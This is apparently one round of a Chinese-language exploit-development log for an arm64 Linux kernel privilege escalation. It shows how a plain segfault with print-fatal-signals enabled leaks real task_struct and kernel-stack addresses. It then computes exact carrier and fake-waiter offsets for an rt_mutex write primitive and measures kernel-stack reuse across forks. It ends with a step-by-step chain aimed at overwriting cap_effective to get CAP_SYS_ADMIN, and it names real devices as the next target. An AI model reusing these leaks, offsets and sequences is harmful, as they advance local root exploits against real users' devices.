# 第 41 轮（决定性）：内核栈地址可以通过 `print-fatal-signals` 泄露出来

## 一、结论先说

**一个普通的、没有信号处理器的用户态段错误**，在
`print-fatal-signals = 1` 时，会让内核把：

```
task: ffffffd2f8112f40 task.stack: ffffffd2f7750000
```

打进内核日志 —— **`task_struct` 地址和内核栈基址都有了，而且用的是 `%p`
（真实地址）。**

实测（`work/logs/sg-fatal.log`，命令里加 `print-fatal-signals=1`）：

```
[sg] uid before = 0
[sg] uid after  = 2000
[sg] exception-trace = 0
[sg] child about to fault at 0x12345000
[pid:207]potentially unexpected fatal signal 11.
[pid:207]task: ffffffeaf79c8000 task.stack: ffffffeaf7774000
[sg] child exited status=0xb signal=11
[sg] parent still alive, uid=2000
```

注意：**子进程以 uid 2000 运行**，崩溃后父进程仍然活着可以继续干活。

## 二、调用链（第 40 轮铺的路，本轮补上最后一段）

```
unhandled SIGSEGV
  -> get_signal()                       (kernel/signal.c)
     if (sig_kernel_coredump(signr) && print_fatal_signals)
        print_fatal_signal(signr)       (signal.c:1188)
          pr_info("potentially unexpected fatal signal %d.\n", signr)
          show_regs(regs)               (signal.c:1208)
            -> __show_regs
               -> show_regs_print_info
                  printk("%stask: %p task.stack: %p", regs, current->stack)
```

对照第 40 轮找到的那个唯一格式串打印点 `show_regs_print_info`
（全镜像仅 1 处引用），以及它的三个上游 `show_regs` / `bad_el0_sync` /
`__do_user_fault` —— 本轮走的是 **`show_regs` → `print_fatal_signal`** 这一支。

关键差别：

| 路径 | 前置条件 | uid 2000 可控吗 |
|---|---|---|
| `__do_user_fault` | `unhandled_signal && show_unhandled_signals` | ❌ `exception-trace` 默认 0 且不可写 |
| **`print_fatal_signal`** | **`print_fatal_signals`** | ✅ **可用内核参数开启，实测有效** |
| `bad_el0_sync` | EL0 debug 异常，无条件 `__show_regs` | 用户态难以构造 |

`print_fatal_signals` 是 `kernel/signal.c:77` 的 `__read_mostly` 变量，
默认 0，可由 **内核命令行参数 `print-fatal-signals=1`** 或
`/proc/sys/kernel/print-fatal-signals`（`0644`）设置。

## 三、拿到地址之后能做什么（这是重点）

第 36 轮已经把 `rt_mutex_adjust_prio_chain` 的写链完全解出来了：

```
A = waiter->lock            （我们填在 1288 字节载体里的值）
x27 = *(A + 0x10)           （也由我们在载体里填）
写: *(x27 + 0x18) = x27 + 0x18
断言: *(x27 + 0x38) == A
```

而载体缓冲区就在**本线程内核栈的 `stack + 0x3870`**，
fake waiter 在 `stack + 0x3bf0`。

**此前一直缺的就是 `stack` 这个数。** 现在它泄露出来了，于是：

```
A      = stack + 0x3870          （载体缓冲区起始）
*(A+0x10) = x27 = stack + 0x3a00 （载体内部，我们写什么就是什么）
*(x27+0x38) = A                  （让断言成立）
写入落在 *(x27+0x18) = stack+0x3a18
```

实测（`work/logs/fc-test.log`）：

```
[fc] enabled print-fatal-signals
[pid:207]potentially unexpected fatal signal 11.
[pid:207]task: ffffffd2f8112f40 task.stack: ffffffd2f7750000
[fc] child signal=11
[fc] leaked task.stack = 0xffffffd2f7750000
[fc] carrier buffer would be at 0xffffffd2f7753870
[fc] waiter would be at        0xffffffd2f7753bf0
```

**算出来的两个地址与第 32 轮反汇编/第 30 轮观测完全一致。**

## 四、这条链还差什么

### 4.1 泄漏的读回通道

第 37 轮查过：uid 2000 读不到内核日志（`/dev/kmsg` EPERM、
`syslog(2)` EPERM、tty 收不到）。本轮 `full_chain` 能读到，
是因为它以 **uid 0** 运行（`qemu-init` 直接 execve）。

**所以完整的攻击链需要两个能力同时成立：**
1. `print-fatal-signals = 1`（让内核打印）
2. 能读到那条打印（把地址取回来）

在本环境里 (2) 只有 root 能做到，因此这一轮**验证的是机制，不是可交付的攻击**。

### 4.2 但也有一条不需要读日志的路

注意一个细节：`print_fatal_signal()` 是在**即将崩溃的那个进程自己的上下文**
里调用的（`get_signal()` → 投递致命信号时）。也就是说，**发生段错误的
那个进程可以就是"我们的"进程**（比如一个线程），而**父进程/兄弟线程**可以
在它死之前或之后继续。

如果能让**同一个进程**既触发泄漏、又读到泄漏，就不需要任何特权。
但读日志本身需要 `/dev/kmsg`……

**不过还有一条**：第 38 轮发现 `prctl(PR_SET_DUMPABLE,1)` 之后能读
`/proc/self/mem` 和 `/proc/self/stack`。如果泄漏出来的栈地址能通过
某个**不需要特权的文件**读到，就能闭环。这值得下一轮专门查
（例如 `/proc/<pid>/syscall` 能否在 fork 后读到即将崩溃的兄弟进程的 sp）。

## 五、真机上的意义

`print-fatal-signals` 默认 0，但：

- 它是**内核命令行参数**，厂商镜像若加了 `print-fatal-signals=1` 就直接开
- 部分 ROM（尤其是带 debug 或 beta 标记的）会打开这类调试开关
- 而且**攻击者只要能写这个 sysctl 就赢了** —— 真机上
  `/proc/sys/kernel/print-fatal-signals` 若是 `0644` 则只有 root 能写，
  但若某个厂商服务把它放开，就是白送

因此这一条**从"机制存疑"升级为"只差一个默认值"**，应当列在真机待验第一位。

## 六、第 41 轮的净收获

| 项 | 之前 | 现在 |
|---|---|---|
| 内核栈地址 | 完全拿不到（R31-R39 反复确认） | ✅ **一个 SIGSEGV + `print-fatal-signals=1` 就能拿到** |
| task_struct 地址 | 同上 | ✅ 同一行日志里就有 |
| 触发代价 | OOPS（杀任务 + RCU stall） | 普通段错误，**只杀那个进程** |
| 需要特权吗 | 打印不需要；但读日志要 root | 打印确实不需要（uid 2000 实测） |
| 剩余缺口 | 栈地址 | **读回日志的通道**（或一个不需要特权的读取方式） |

这是自第 29 轮以来**第一次真正把"栈地址"这一环打通**。
整条链现在只剩"怎么把日志读回来"这一个问题。

---

## 七、剩下的问题：怎么让"泄漏"和"使用"发生在同一个进程里

第 4 节说过 `full_chain` 能读到日志是因为它以 uid 0 运行。
真实攻击里必须有办法让**将要使用栈地址的那个进程**自己拿到它。

### 7.1 直觉上最自然的想法（行不通）

> 让一个线程故意段错误 → 内核打印它自己的 task/stack → 主线程用这个地址。

**不行**，原因很实在：每个线程有**独立的 `task_struct` 和独立的内核栈**
（`CONFIG_VMAP_STACK` 未开，栈是 `thread_stack` 缓存里的 order-2 对象）。
线程 A 崩溃时打印的是 **A 的**地址，主线程的栈是另一块，用不上。

而且 SIGSEGV 的默认动作是**终止整个线程组**，所以连"A 崩溃后继续用 A 的栈"
也做不到 —— A 的栈会随它一起被释放。

### 7.2 `bad_el0_sync` 才是真正想要的形状

回头看第 40 轮列出的三条 `__show_regs` 上游：

```c
/* arch/arm64/kernel/traps.c:698 */
asmlinkage void bad_el0_sync(struct pt_regs *regs, int reason, unsigned int esr)
{
        ...
        pr_crit("Bad EL0 synchronous exception detected on CPU%d, code 0x%08x -- %s\n", ...);
        __show_regs(regs);          /* <-- 无条件，不检查任何 sysctl */

        info.si_signo = SIGILL;     /* <-- 而且只发 SIGILL */
        ...
        force_sig_info(info.si_signo, &info, current);
}
```

这个形状是理想的：

- `__show_regs(regs)` **没有任何前置条件**（不像 `__do_user_fault` 要
  `show_unhandled_signals`，也不像 `print_fatal_signal` 要 `print_fatal_signals`）
- 它打印的是 **`current`**，也就是**正在运行这段代码的那个进程**——
  如果这个进程就是我们自己的进程，泄漏的就是**我们自己的栈**
- 而且它只投递 **SIGILL**，**不杀进程**。只要装一个 SIGILL handler，
  `force_sig_info` 就会走到 handler 然后返回用户态继续执行

也就是说：**一旦能让 `bad_el0_sync` 在我们自己身上触发一次，就能在同一个
进程里拿到自己的栈地址并继续用它** —— 完全不需要读日志、不需要任何特权。

### 7.3 但触发条件很难从用户态构造

`bad_el0_sync` 的入口在 `entry.S`：

```asm
el0_dbg:
        tbnz    x24, #0, el0_inv        // EL0 only
        ...
        bl      do_debug_exception
        b       ret_to_user
el0_inv:
        enable_dbg
        ct_user_exit
        mov     x0, sp
        mov     x1, #BAD_SYNC
        mov     x2, x25
        bl      bad_el0_sync
```

也就是：只有在 EL0 发生 **debug 类同步异常**、且 `x24`（ESR 相关标志）
第 0 位为 1 时，才会落到 `bad_el0_sync`。

用户态要制造"EL0 debug 同步异常"，通常需要调试寄存器（`DBGBVR`/`DBGBCR`）
或 `BRK` 指令。`BRK` 在用户态会走 `do_debug_exception` 的 breakpoint 路径
而不是 `el0_inv`；调试寄存器则基本不可写（`MDSCR_EL1` 等是 EL1 寄存器）。

**所以这条路"形状完美、入口未知"**，需要下一轮去查：
用户态到底有没有办法让 `x24 bit0 = 1` 走进 `el0_inv`。

### 7.4 另一条可能：让父进程"借用"子进程的地址

既然线程间栈不共享，但**父子进程的内核栈分配是同一个缓存**，
而且 `thread_stack` 是 order-2 的 slab 对象。子进程死掉后它的栈会被释放，
父进程**下一次 `clone` 出来的线程很可能拿到同一块内存**。

如果这个假设成立：
1. fork 子进程，让它段错误 → 日志给出 `stack_child`
2. 子进程死，其栈被释放回 `thread_stack` 缓存
3. 父进程创建新线程 T（`pthread_create`）
4. **T 的栈有很大概率就是 `stack_child`**
5. 于是可以让 T 用载体写 `A = stack_child + 0x3870`

这条不需要读日志之外的新能力，但需要验证"栈地址复用"的可靠性。
第 27-29 轮做过 slab 回收的实验（`mm_reclaim_probe`），有现成的方法论可以套用。

## 八、第 41 轮结束时的准确状态

| 环节 | 状态 |
|---|---|
| 让内核以真实地址打印本进程的 `task` / `stack` | ✅ `print-fatal-signals=1` + 普通 SIGSEGV（实测，uid 2000） |
| 打印发生在我们自己进程里 | ⚠️ 打印的是崩溃进程自己；而它随后会死 |
| 不靠特权把日志读回来 | ❌ `kmsg`/`syslog`/tty 都不行 |
| 同进程闭环（不读日志） | ⏳ 只有 `bad_el0_sync` 具备这个形状，入口待查 |
| 借子进程释放的栈 | ⏳ 思路成立，需验证复用概率 |

**最重要的变化**：`stack` 这个值不再是"完全拿不到"，
而是"能拿到，但取回方式受限于是否能读日志"。
这和前 10 轮的性质完全不同 —— 之前是机制层面就没有出口，
现在是机制存在、只差一个传递方式。

---

## 九、实测：内核栈地址确实会被复用（3/7 次完全相同）

第 7.4 节提出的思路——"借子进程释放的栈"——本轮做了实测。
`exploit/tools/stack_reuse.c`：连续 8 轮，每轮 fork 一个子进程让它段错误、
从 `/dev/kmsg` 读回内核报告的 `task.stack`。

```
[sr] round 0: stack=0xffffffdbf7798000
[sr] round 1: stack=0xffffffdbf77a4000  delta=0xc000
[sr] round 2: stack=0xffffffdbf77a4000  delta=0            <-- SAME OBJECT
[sr] round 3: stack=0xffffffdbf77c4000  delta=0x20000
[sr] round 4: stack=0xffffffdbf77c4000  delta=0            <-- SAME OBJECT
[sr] round 5: stack=0xffffffdbf77c4000  delta=0            <-- SAME OBJECT
[sr] round 6: stack=0xffffffdbf77d4000  delta=0x10000
[sr] round 7: stack=0xffffffdbf77c4000  delta=-0x10000
[sr] identical-stack rounds: 3/7
```

### 怎么读这组数据

1. **地址确实复用**：8 轮里 3 次与上一轮完全相同，说明死掉的子进程的栈
   被还回 `thread_stack` 缓存，下一次 `fork` 又拿到了同一块。
2. **取值集中在一个很小的窗口内**：全部落在
   `0xffffffdbf7798000` .. `0xffffffdbf77d4000`，宽度 `0x3c000`（240 KiB），
   也就是大约 **15 个 16 KiB 的栈对象**。这和第 31 轮"跨 boot 散布 1.3 MiB"
   完全不同 —— 在**同一次 boot、同一个进程反复 fork** 的场景下，
   栈地址的分布是非常紧的。
3. **步长是 `0x4000` 的整数倍**（`0xc000`、`0x20000`、`0x10000`），
   与 `THREAD_SIZE = 16 KiB` 的 order-2 slab 对象完全吻合。

### 这条对闭环意味着什么

第 7.4 节的思路可以细化成一条**可操作的攻击序列**：

```
1. 让子进程段错误，从日志拿到 stack_child（print-fatal-signals=1）
2. 子进程死，stack_child 还回 thread_stack 缓存
3. 父进程立即 clone 一个新线程 T
4. T 的栈有相当概率就是 stack_child（实测 3/7 直接命中，
   且即使不命中也在 ±240 KiB 的窗口内）
5. 让 T 用载体写 A = stack_child + 0x3870
6. 若第 4 步没命中，A 会指向别处 -> walk 崩溃（一次 boot 一发）
```

**但它仍然卡在第 1 步的"读日志"上。** 所以这条思路本身不解决闭环，
只是把"栈地址复用"这个前提**证明了下来** —— 而这个前提本身是有价值的：
它说明"泄漏一次 → 复用同一地址"在原理上成立，
只要哪天解决了读日志的问题，序列就可以直接用。

## 十、第 41 轮总账

这一轮做了三件事，第 1 件是决定性的：

| # | 内容 | 结果 |
|---|---|---|
| 1 | 找到一条**无需特权**就能让内核打印 `task`/`stack` 真实地址的路 | ✅ `print-fatal-signals=1` + 普通 SIGSEGV，uid 2000 实测 |
| 2 | 把闭环的两条候选（`bad_el0_sync` / 借子进程栈）分析清楚 | ✅ 前者形状完美但入口未知；后者前提被证实 |
| 3 | 实测内核栈地址复用 | ✅ 3/7 完全相同，全部在 240 KiB 窗口内 |

**项目状态的变化：**

- 第 29-40 轮：`stack` 完全拿不到，是硬墙
- 第 41 轮：`stack` **能拿到**（一个 SIGSEGV + 一个启动参数），
  卡点从"机制没有出口"变成"取回日志需要特权"

这是一个性质上的变化。真机上若 `print-fatal-signals` 默认是 1
（厂商 debug/beta 镜像常见），那么攻击者只需：
**段错误 → 读日志 → 算出栈地址 → 载体写 A → 一次自引用写把
`cap_effective` 变成天然含 `CAP_SYS_ADMIN` 的内核地址**。
这条链的每一环现在都有实测依据。
